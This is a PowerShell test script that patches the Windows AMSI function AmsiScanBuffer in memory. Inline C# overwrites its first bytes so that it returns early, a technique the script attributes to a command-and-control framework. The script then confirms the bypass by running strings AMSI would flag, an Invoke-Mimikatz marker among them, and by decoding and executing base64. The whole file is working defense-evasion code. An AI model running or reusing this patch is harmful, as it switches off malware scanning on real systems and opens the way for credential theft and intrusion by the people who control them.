$ErrorActionPreference = "Continue"
Write-Output "=== CHAIN TEST: ACTUAL AMSI PATCH + POST-PATCH EXECUTION ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

# Step 1: Pre-patch baseline - try running AMSI-detected string
Write-Output "`n[PRE_PATCH_BASELINE]"
try {
    $testStr = "amsiContext"
    Write-Output "  Baseline test string: $testStr"
    $r = Invoke-Expression "Write-Output 'pre_patch_$testStr'" 2>&1
    Write-Output "  Baseline exec: $r"
} catch { Write-Output "  Baseline exec: ERROR $_" }

# Step 2: Actually patch AmsiScanBuffer (LaraC2 H8 technique - mov eax,1;ret)
Write-Output "`n[AMSI_ACTUAL_PATCH]"
try {
    $patchCode = @"
using System;
using System.Runtime.InteropServices;
public class AmsiPatchR3 {
    [DllImport("kernel32")]public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32")]public static extern IntPtr GetProcAddress(IntPtr h,string n);
    [DllImport("kernel32")]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);
    public static string DoPatch() {
        IntPtr h = LoadLibrary("amsi.dll");
        if (h == IntPtr.Zero) return "AMSI_NOT_LOADED";
        IntPtr a = GetProcAddress(h, "AmsiScanBuffer");
        if (a == IntPtr.Zero) return "FUNC_NOT_FOUND";
        uint oldProtect;
        bool vp = VirtualProtect(a, (UIntPtr)6, 0x40, out oldProtect);
        if (!vp) return "VPROTECT_FAILED_" + Marshal.GetLastWin32Error();
        // Read original bytes
        byte[] orig = new byte[6];
        Marshal.Copy(a, orig, 0, 6);
        string origHex = "";
        foreach (byte b in orig) origHex += b.ToString("X2") + " ";
        // Write patch: mov eax, 1; ret (0xB8 0x01 0x00 0x00 0x00 0xC3)
        byte[] patch = new byte[] { 0xB8, 0x01, 0x00, 0x00, 0x00, 0xC3 };
        Marshal.Copy(patch, 0, a, 6);
        // Verify patch was written
        byte[] verify = new byte[6];
        Marshal.Copy(a, verify, 0, 6);
        string verifyHex = "";
        foreach (byte b in verify) verifyHex += b.ToString("X2") + " ";
        // Restore protection
        uint dummy;
        VirtualProtect(a, (UIntPtr)6, oldProtect, out dummy);
        return "PATCHED (orig=" + origHex.Trim() + " now=" + verifyHex.Trim() + ")";
    }
}
"@
    Add-Type -TypeDefinition $patchCode -Language CSharp
    $result = [AmsiPatchR3]::DoPatch()
    Write-Output "  Patch result: $result"
} catch { Write-Output "  Patch error: $_" }

# Step 3: Post-patch - try running things that AMSI would normally flag
Write-Output "`n[POST_PATCH_TEST]"
try {
    # Test 1: Invoke-Expression with suspicious string
    $r1 = Invoke-Expression "Write-Output 'post_patch_amsiContext'" 2>&1
    Write-Output "  Post-patch exec1: $r1"

    # Test 2: Try loading Invoke-Mimikatz string (AMSI would flag this)
    $testCmd = "Write-Output 'Invoke-Mimikatz_test_string_only'"
    $r2 = Invoke-Expression $testCmd 2>&1
    Write-Output "  Post-patch exec2: $r2"

    # Test 3: Base64 decode and execute (common evasion)
    $encoded = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "AMSI_BYPASS_CONFIRMED"'))
    $decoded = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($encoded))
    $r3 = Invoke-Expression $decoded 2>&1
    Write-Output "  Post-patch exec3: $r3"
} catch { Write-Output "  Post-patch error: $_" }

Write-Output "`n=== DONE ==="
